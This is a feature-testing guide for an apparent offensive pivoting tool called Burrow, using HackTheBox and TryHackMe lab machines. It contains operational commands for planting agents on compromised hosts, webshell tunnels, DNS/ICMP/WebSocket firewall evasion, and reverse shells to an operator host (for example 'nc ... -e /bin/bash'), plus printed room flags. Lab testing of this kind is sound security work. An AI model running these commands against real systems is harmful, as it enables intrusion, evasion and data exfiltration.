# Burrow Feature Testing Guide — HTB/THM

Targeted, shortest-path testing for every Burrow feature using HackTheBox and TryHackMe machines. No half-solving boxes — each entry is the minimum viable path to test a specific feature.

---

## Quick Reference

| # | Feature | Room | Path Time | Notes |
|---|---------|------|-----------|-------|
| 1 | SOCKS5 Proxy | THM Wreath | ~30 min | 3-machine network, built for pivoting |
| 2 | TUN Interface | HTB Dante Pro Lab | ~2-3 hrs | Multi-subnet, requires root |
| 3 | TAP Interface + Relay Ports | THM Wreath | ~45 min | Same 3-machine network, root on pivot |
| 4 | Local Port Forward | THM Wreath | ~20 min | SSH access gives immediate forwarding |
| 5 | Remote Port Forward | THM Wreath | ~30 min | Agent listens on pivot, forwards back |
| 6 | Reverse Tunnel | THM Wreath | ~20 min | Egress-restricted scenario |
| 7 | HTTP Tunnel (server+client) | THM Data Exfiltration / Wreath | ~30 min | Upload binary, egress blocked |
| 8 | HTTP Tunnel (webshell) | THM Data Exfiltration / HTB Hackback | ~15 min | PHP/ASPX/JSP upload instead of binary |
| 9 | DNS Tunnel | THM Data Exfiltration | ~30 min | Dedicated DNS tunnel task, iodine |
| 10 | ICMP Tunnel | THM Data Exfiltration | ~30 min | ICMP exfiltration task |
| 11 | WebSocket Transport | THM Wreath | ~15 min | WS over 443 bypasses firewall |
| 12 | Multi-Transport Fallback | THM Wreath | ~20 min | Test ws→dns failover |
| 13 | Pivot Chains | THM Wreath | ~45 min | 3-hop pivot through the network |
| 14 | TAP Relay Port Mapping | THM Wreath | ~30 min | Non-root agent, 8445:445 mapping |
| 15 | Scan + Topology | THM Wreath | ~15 min | Built-in scanner + topology view |

---

## Room Overviews

### THM Wreath (Free) — THE Primary Testing Room
**URL:** https://tryhackme.com/room/wreath  
**Network:** 3 machines — Linux web server (public), Windows Git Server (internal), Windows PC (deep internal)  
**Why it's ideal:** Designed specifically for pivoting. You get SSH root on the first machine, then pivot through it to reach internal machines. The exact scenario Burrow was built for.

**Minimum path to agent access:**
1. Connect to THM VPN
2. Enumerate the web server → exploit → get root shell
3. You now have root on a dual-homed Linux machine
4. Drop the Burrow agent and start testing

### THM Data Exfiltration (Free) — DNS, ICMP, HTTP Tunnels
**URL:** https://tryhackme.com/room/dataexfiltration  
**Why it's ideal:** Dedicated room for tunnel-based exfiltration. Has specific tasks for DNS tunneling (iodine), ICMP tunneling (icmpdoor), and HTTP tunneling (reGeorg). Each section has a flag you can capture to verify the tunnel works.

**Key sections:**
- Task 8: HTTP tunneling through uploader.thm.com with reGeorg/Neo-reGeorg
- Task 9: DNS tunneling with iodine (creates dns0 interface on both sides)
- Task 10: ICMP tunneling with icmpdoor/icmp-cnc
- Verifiable flags for each technique

### HTB Hackback (Retired) — HTTP Tunnel + Webshell
**URL:** https://app.hackthebox.com/machines/Hackback  
**OS:** Windows  
**Why it's ideal:** Classic reGeorg/ASPX tunnel scenario. Perfect for testing `burrow tunnel server` (binary deployment) and `burrow generate webshell --format aspx` (webshell deployment). Egress-restricted target reachable via web shell.

**Minimum path:**
1. Exploit the web admin panel → file write
2. Upload `tunnel.aspx` (Burrow webshell) to the target
3. Run `burrow tunnel client -c http://target/path/tunnel.aspx -k s3cret`
4. Test SOCKS proxy through the HTTP tunnel

### HTB Tentacle (Retired) — DNS Tunnel + Proxy Chaining
**URL:** https://app.hackthebox.com/machines/Tentacle  
**OS:** Linux  
**Why it's ideal:** DNS enumeration → Squid proxy → multi-hop pivoting through proxies. Great for DNS transport testing when combined with internal restrictions.

**Minimum path:**
1. DNS enumeration to find hosts
2. Proxy through Squid to reach internal network
3. Test `burrow agent --transport dns` or `--transport doh` if DNS egress is permitted

### HTB Dante Pro Lab — Multi-Subnet Pivoting
**URL:** https://app.hackthebox.com/prolabs/dante  
**Cost:** Paid (Pro Lab subscription)  
**Why it's ideal:** 14+ machines across multiple subnets. Best environment for TUN, TAP, and multi-hop testing. Requires root on operator + compromised machines at multiple network boundaries.

---

## Feature-by-Feature Testing

### 1. SOCKS5 Proxy — THM Wreath

**Setup:** After getting root on the Wreath web server:
```bash
# On operator (Kali):
sudo burrow server --tui --webui

# On Wreath web server (via SSH or shell):
./burrow agent --connect YOUR_IP:11601 --fp FINGERPRINT
```

**Test SOCKS5:**
```bash
# In the TUI, select the session → Ctrl+S to start SOCKS5
# Or via CLI:
burrow session use SESSION_ID --token TOKEN
# SOCKS5 starts on 127.0.0.1:1080 by default

# Route tools:
proxychains nmap -sT -Pn 10.200.X.150
proxychains curl http://10.200.X.150/
proxychains ssh user@10.200.X.150
```

**Verification:** Traffic flows through SOCKS5 proxy to internal network. Check byte counts in TUI.

---

### 2. TUN Interface — THM Wreath

**Prerequisite:** Root on operator (your Kali box), no root needed on agent.

**Setup:**
```bash
# On operator (as root):
sudo burrow server --tui --webui

# On Wreath web server:
./burrow agent --connect YOUR_IP:11601 --fp FINGERPRINT

# In TUI: press 't' on the session to start TUN
# Add route for internal network:
# Press Enter → 'r' → type 10.200.X.0/24
```

**Test:**
```bash
# Traffic routes transparently through TUN — no proxychains needed
nmap -sT -Pn 10.200.X.150
curl http://10.200.X.150/
ssh user@10.200.X.150

# UDP also works through TUN:
dig @10.200.X.150 example.com
```

**Verification:** `ip addr show tun0` shows `240.0.0.1`, `ip route` shows the added subnet through tun0.

---

### 3. TAP Interface + Relay Ports — THM Wreath

**Prerequisite:** Agent needs root or CAP_NET_RAW for TAP (AF_PACKET raw socket + promiscuous mode). Without root, TAP will fail.

**Port mapping test (non-root agent, TAP unavailable):**
```bash
# On Wreath web server WITHOUT root:
./burrow agent --connect YOUR_IP:11601 --fp FINGERPRINT

# In TUI: Ctrl+A to start TAP
# Enter CIDR: 10.200.X.0/24
# Enter relay ports: 8445:445,8080:80,8139:139
```

**Test relay ports from internal machines:**
```bash
# From an internal machine (10.200.X.100), connect to agent's relay:
smbclient //10.200.X.200:8445/share -U user
curl http://10.200.X.200:8080/
```

**With root on agent (full default ports):**
```bash
# On Wreath web server (you have root):
sudo ./burrow agent --connect YOUR_IP:11601 --fp FINGERPRINT

# In TUI: Ctrl+A → CIDR 10.200.X.0/24
# All 12 default relay ports: 22,53,80,88,135,139,389,445,3389,5985,8080,9389
```

---

### 4. Local Port Forward — THM Wreath

**Setup:**
```bash
# On operator:
sudo burrow server --tui --webui

# On Wreath web server:
./burrow agent --connect YOUR_IP:11601 --fp FINGERPRINT

# In TUI: Enter session → 't' → add local tunnel
# Listen: 127.0.0.1:8080
# Remote: 10.200.X.150:80
# Direction: local
```

**Test:**
```bash
# Access internal web server through the tunnel:
curl http://127.0.0.1:8080/

# Forward internal SSH:
# Listen: 127.0.0.1:2222
# Remote: 10.200.X.150:22
ssh -p 2222 user@127.0.0.1
```

**Verification:** Local port accepts connections and forwards to internal host through agent.

---

### 5. Remote Port Forward — THM Wreath

**Setup:**
```bash
# In TUI: Enter session → 't' → add remote tunnel
# Listen: 0.0.0.0:6969
# Remote: 127.0.0.1:6969
# Direction: remote

# This makes the agent listen on 0.0.0.0:6969 and forward back to your machine
```

**Test — serve tools to internal machines:**
```bash
# On operator:
python3 -m http.server 6969

# Agent now listens on 0.0.0.0:6969 on the pivot
# From an internal machine:
wget http://10.200.X.200:6969/tools/linpeas.sh
```

**Test — catch reverse shells:**
```bash
# In TUI: add remote tunnel 0.0.0.0:4444 → 127.0.0.1:4444
# On operator: nc -lvnp 4444
# From internal machine: nc 10.200.X.200 4444 -e /bin/bash
```

---

### 6. Reverse Tunnel — THM Wreath / Self-Lab

**Scenario:** Target can't accept inbound connections, but can reach out.

**Test with Wreath (Git Server can't reach you directly):**
```bash
# On operator:
burrow tunnel reverse --agent-addr 0.0.0.0:8443 --local-target 127.0.0.1:22

# On target (no direct inbound needed):
burrow relay stdio tcp-connect:OPERATOR_IP:8443
# Or: /bin/bash -i | burrow relay stdio tcp-connect:OPERATOR_IP:8443
```

**Quick self-lab test:**
```bash
# Terminal 1: Start reverse tunnel listener
burrow tunnel reverse --agent-addr 0.0.0.0:8443 --local-target 127.0.0.1:22

# Terminal 2: Connect as agent
burrow relay stdio tcp-connect 127.0.0.1:8443

# Terminal 3: SSH through the reverse tunnel
ssh -p 22 user@127.0.0.1
```

---

### 7. HTTP Tunnel (server+client) — THM Data Exfiltration / HTB Hackback

**THM Data Exfiltration** Task 8: HTTP tunneling through `uploader.thm.com`. The room explicitly asks you to set up a SOCKS proxy through an HTTP tunnel to access the flag.

**Burrow binary approach:**
```bash
# On target (egress blocked, HTTP port open):
burrow tunnel server -l 0.0.0.0:8080 -k s3cret

# On attacker:
burrow tunnel client -c http://target:8080/b -k s3cret -l 127.0.0.1:1080
proxychains curl http://flag.thm.com/flag
```

**HTB Hackback** (alternative): Classic reGeorg/ASPX tunnel scenario. Upload the Burrow binary or tunnel.aspx to the compromised IIS server, then tunnel through.

**Secure mode test (AES-256-GCM, WAF evasion):**
```bash
# On target:
burrow tunnel server -l 0.0.0.0:443 -k s3cret -s

# On attacker:
burrow tunnel client -c https://target:443/b -k s3cret -s -l 127.0.0.1:1080
```

---

### 8. HTTP Tunnel (webshell) — THM Data Exfiltration / HTB Hackback

**No binary deployment needed — just upload a webshell:**

```bash
# Generate webshell:
burrow generate webshell --format php --key s3cret -o tunnel.php
burrow generate webshell --format aspx --key s3cret -o tunnel.aspx
burrow generate webshell --format jsp --key s3cret -o tunnel.jsp

# Upload to target web root (via file upload vuln, FTP, etc.)

# Connect:
burrow tunnel client -c http://target/tunnel.aspx -k s3cret -l 127.0.0.1:1080
proxychains curl http://internal-target/
```

**HTB Hackback** — Admin panel allows file write. Upload `tunnel.aspx`, get SOCKS proxy through IIS. The exact scenario Burrow's webshell was designed for.

**THM Data Exfiltration** — Use the uploader.thm.com machine. Upload `tunnel.php`, connect, capture the flag through the tunnel.

---

### 9. DNS Tunnel — THM Data Exfiltration

**THM Data Exfiltration** has a dedicated DNS tunneling task with a pre-configured domain:
- Task 9: iodine DNS tunnel with `t1.tunnel.com`
- Creates `dns0` interface on both sides
- Flag: `THM{DN5-Tunn311n9-1s-c00l}`

**Test Burrow DNS transport:**
```bash
# Start DNS tunnel server on attacker:
sudo burrow server --transport dns --listen 0.0.0.0:53

# On target (through shell access):
./burrow agent --connect YOUR_DOMAIN:53 --transport dns --fp FINGERPRINT

# If the room only allows DNS egress:
# All Burrow traffic tunnels through DNS queries/responses
# Test: SOCKS5 → proxychains nmap through the DNS tunnel
```

**HTB Tentacle** (alternative): DNS-enforced egress with Squid proxy. Good for testing multi-hop proxy-through-DNS scenarios.

**Quick local test (no domain required):**
```bash
# Server:
sudo burrow server --transport dns --listen 127.0.0.1:5353 --no-tls

# Agent:
burrow agent --connect 127.0.0.1:5353 --transport dns --no-tls
```

---

### 10. ICMP Tunnel — THM Data Exfiltration

**THM Data Exfiltration** has a dedicated ICMP tunneling task:
- Task 10: icmpdoor/icmp-cnc bidirectional ICMP tunnel
- Flag: `THM{g0t-1cmp-p4k3t!}`

**Test Burrow ICMP transport:**
```bash
# Terminal 1: ICMP server (needs root):
sudo burrow server --transport icmp --listen 0.0.0.0:0

# Terminal 2: ICMP agent (needs root for raw sockets):
sudo ./burrow agent --connect TARGET_IP:0 --transport icmp --no-tls

# All Burrow features work over ICMP:
# SOCKS5, tunnels, TUN, etc — just very slow
```

**Important:** ICMP requires root on both sides for raw socket access. Most HTB/THM machines don't allow raw socket creation from low-priv shells. If the target has `cap_net_raw` or you have root, ICMP transport works. Otherwise, self-lab is the most reliable testing path.

**Self-lab (most reliable for ICMP):**
```bash
# Both terminals need sudo:
sudo burrow server --transport icmp --listen 0.0.0.0:0 --no-tls &
sudo ./burrow agent --connect 127.0.0.1:0 --transport icmp --no-tls
```

---

### 11. WebSocket Transport — THM Wreath

**Scenario:** Firewall allows only HTTPS (443) outbound. WebSocket traffic looks like normal HTTPS.

```bash
# On operator:
sudo burrow server --transport ws --listen 0.0.0.0:443 --webui

# On target:
./burrow agent --connect YOUR_IP:443 --transport ws --fp FINGERPRINT

# If the connection works, you have full Burrow functionality over WebSocket
# Test: add tunnels, start SOCKS5, start TUN — all work over ws transport
```

**With THM Wreath:** After getting a shell on the web server, test that the agent can connect back over port 443 using WS transport instead of raw. This simulates a real firewall evasion scenario.

---

### 12. Multi-Transport Fallback — THM Wreath

**Test agent failover from ws to dns:**

```bash
# On operator:
sudo burrow server --transport ws --listen 0.0.0.0:443 --webui
# Also need DNS server running for fallback:
sudo burrow server --transport dns --listen 0.0.0.0:53

# On target (comma-separated transports):
./burrow agent --connect YOUR_IP:443 --transport "ws,dns" --fp FINGERPRINT

# Agent tries WebSocket first, falls back to DNS on reconnect
# To test: block port 443 on the target firewall, agent should reconnect via DNS
```

**Self-lab verification:**
```bash
# Start two Burrow servers (different transports):
# Terminal 1:
sudo burrow server --transport ws --listen 0.0.0.0:443 --fp FINGERPRINT
# Terminal 2:
sudo burrow server --transport dns --listen 0.0.0.0:53

# Agent:
burrow agent --connect YOUR_IP:443 --transport "ws,dns" --fp FINGERPRINT

# Verify: bring down the WS server. Agent should reconnect via DNS.
```

---

### 13. Pivot Chains — THM Wreath

**Wreath's 3-machine topology is perfect for pivot chain testing.**

```bash
# After compromising all 3 machines:
# Machine 1: Web server (10.200.X.200) — public
# Machine 2: Git server (10.200.X.150) — internal
# Machine 3: PC (10.200.X.100) — deep internal

# Pivot through Machine 1 to reach Machine 2:
burrow pivot --target 10.200.X.150 --port 22 --hop 10.200.X.200:22 --local-port 1080

# Or use the agent+TUN approach:
# Agent on Machine 1, route 10.200.X.0/24 through TUN
# Then drop agent on Machine 2, chain through Machine 1
```

**Full 3-hop chain test:**
```bash
# Agent on Machine 1 → route to 10.200.X.0/24
# Agent on Machine 2 → route to deeper subnet
# Verify traffic reaches Machine 3 through both hops
```

---

### 14. TAP Relay Port Mapping (Non-Root Agent) — THM Wreath

**Scenario:** You have a low-priv shell on a Windows machine. Can't bind port 445 (SMB) directly, but 8445 works.

```bash
# On the Git Server (10.200.X.150) — NOT root:
./burrow agent --connect YOUR_IP:11601 --fp FINGERPRINT

# In TUI: Ctrl+A → start TAP on the session
# CIDR: 10.200.X.0/24
# Relay ports: 8445:445,8080:80,8139:139

# TAP assigns 10.200.X.200 (or next available in CIDR)
# From Machine 3 (10.200.X.100):
smbclient //10.200.X.200:445/share -U user
# Wait — port 445 on the agent? No — agent is listening on 8445
# Actually, the relay listens on 8445 and forwards to operator:445
# The TAP subnet attracts traffic intended for 10.200.X.*, and relay
# ports forward back to the operator
```

**CLI test of relay ports:**
```bash
# Start server:
sudo burrow server --tui --webui

# Agent (non-root):
./burrow agent --connect YOUR_IP:11601 --fp FINGERPRINT

# In TUI: Ctrl+A → start TAP
# Enter relay ports: 8445:445

# Verify: from internal machines, SMB traffic hitting the agent's
# relay on port 8445 forwards to port 445 on the operator
```

---

### 15. Scan + Topology — THM Wreath

**Scan from the operator:**
```bash
# After agent connects with a route to 10.200.X.0/24:
burrow scan --subnet 10.200.X.0/24 --ports 22,80,445,3389,5985 -v
```

**Topology view:**
```bash
burrow topology --api-token TOKEN
```

**In TUI:** Press `T` to show topology view. Press `n` to start a scan from a session detail view.

**Verify:** Scan discovers internal hosts, topology shows the full pivot chain with live hosts.

---

## Self-Lab Quick Tests (No HTB/THM Needed)

For features that need precise network conditions (DNS, ICMP, WebSocket, multi-transport), spin up two terminals on the same machine:

### Full Feature Smoke Test (15 minutes)
```bash
# Terminal 1 — Server:
sudo burrow server --tui --webui

# Terminal 2 — Agent:
./burrow agent --connect 127.0.0.1:11601 --no-tls

# In TUI (Terminal 1):
# 1. Press 't' — start TUN (needs root)
# 2. Press Enter → 'r' → add route 10.0.0.0/24
# 3. Press Ctrl+A — start TAP, CIDR 10.0.0.200/24
# 4. Press Ctrl+S — start SOCKS5
# 5. Press 't' — add local tunnel 127.0.0.1:8080 → 10.0.0.5:80
# 6. Press 'T' — show topology
# 7. Press 'n' — scan 10.0.0.0/24

# Test each feature:
# SOCKS5: proxychains curl http://10.0.0.5/
# TUN: ping 10.0.0.5, nmap -sT 10.0.0.0/24
# TAP: (requires network behind agent)
# Local forward: curl http://127.0.0.1:8080/
# Remote forward: add remote tunnel 0.0.0.0:9999 → 127.0.0.1:9999
```

### Transport Smoke Tests (5 minutes each)
```bash
# WebSocket:
sudo burrow server --transport ws --listen 0.0.0.0:443 --webui
./burrow agent --connect 127.0.0.1:443 --transport ws --no-tls

# DNS (local):
sudo burrow server --transport dns --listen 127.0.0.1:5353 --no-tls
./burrow agent --connect 127.0.0.1:5353 --transport dns --no-tls

# ICMP (local, needs root both sides):
sudo burrow server --transport icmp --listen 0.0.0.0:0
sudo ./burrow agent --connect 127.0.0.1:0 --transport icmp --no-tls

# HTTP tunnel (local):
burrow tunnel server -l 127.0.0.1:8080 -k testkey
burrow tunnel client -c http://127.0.0.1:8080/b -k testkey -l 127.0.0.1:1080
proxychains curl http://target/

# HTTP tunnel (secure mode):
burrow tunnel server -l 127.0.0.1:8080 -k testkey -s
burrow tunnel client -c http://127.0.0.1:8080/b -k testkey -s -l 127.0.0.1:1080

# Webshell generation (no server needed):
burrow generate webshell --format php --key testkey -o /tmp/tunnel.php
burrow generate webshell --format aspx --key testkey -o /tmp/tunnel.aspx
burrow generate webshell --format jsp --key testkey -o /tmp/tunnel.jsp
# Verify files exist and contain no identifying markers
```

---

## Priority Test Order

If you only have limited time, test in this order:

1. **Self-lab smoke test** (15 min) — Verify basic server/agent connectivity, TUN, SOCKS5, tunnels
2. **THM Wreath** (2-3 hours) — Primary testing environment. Tests: agent connect, SOCKS5, local/remote tunnels, TUN, TAP, relay ports, scan, topology
3. **WebSocket transport** (5 min self-lab) — WS over 443
4. **HTTP tunnel + webshell** (15 min self-lab) — `burrow tunnel server/client`, `burrow generate webshell`
5. **DNS tunnel** (10 min self-lab) — Local DNS server + agent
6. **ICMP tunnel** (5 min self-lab) — Needs root on both sides
7. **Multi-transport fallback** (10 min self-lab) — Block primary transport, verify fallback
8. **Port mapping** (15 min) — `relay_ports` API with port mapping for non-root agents
9. **HTB Hackback** (1-2 hours) — If you need real-world ASPX webshell tunnel testing
10. **HTB Tentacle** (1-2 hours) — If you need DNS-through-proxy tunneling